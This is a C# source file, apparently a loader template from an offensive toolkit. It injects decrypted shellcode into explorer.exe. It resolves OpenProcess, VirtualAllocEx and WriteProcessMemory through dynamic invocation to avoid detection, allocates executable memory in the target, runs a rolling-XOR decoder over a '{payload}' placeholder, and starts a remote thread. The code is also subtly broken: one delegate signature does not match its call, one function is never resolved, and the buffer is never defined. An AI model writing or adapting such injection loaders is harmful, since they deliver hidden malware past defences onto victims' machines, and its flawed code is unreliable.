using System;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Text;

namespace Injection
{
    class ProgramKernel32
    {
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr OpenProcessDelegate(uint processAccess, bool bInheritHandle, int processId);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr VirtualAllocExDelegate(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool WriteProcessMemoryDelegate(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr CreateRemoteThreadDelegate(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    
        public static void run()
        {

            IntPtr pOpenProcess = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "OpenProcess");
            OpenProcessDelegate OpenProcess = (OpenProcessDelegate)Marshal.GetDelegateForFunctionPointer(pOpenProcess, typeof(OpenProcessDelegate));

            IntPtr pVirtualAllocEx = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "VirtualAllocEx");
            VirtualAllocExDelegate VirtualAllocEx = (VirtualAllocExDelegate)Marshal.GetDelegateForFunctionPointer(pVirtualAllocEx, typeof(VirtualAllocExDelegate));

            IntPtr pWriteProcessMemory = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "WriteProcessMemory");
            WriteProcessMemoryDelegate WriteProcessMemory = (WriteProcessMemoryDelegate)Marshal.GetDelegateForFunctionPointer(pWriteProcessMemory, typeof(WriteProcessMemoryDelegate));


            Process[] processes = Process.GetProcessesByName("explorer");
            if (processes.Length == 0)
            {
                Console.WriteLine("Explorer process not found.");
                return;
            }
            IntPtr hProcess = OpenProcess(0x001F0FFF, false, processes[0].Id);
            


            IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, 0x1000, 0x3000, 0x40);
            {payload}
            CustomDecoder.DecryptRollingXORMultiSeed(buf);
            IntPtr outSize;
            WriteProcessMemory(hProcess, addr, buf, buf.Length, out outSize);
            IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
        }            
    }
}
    


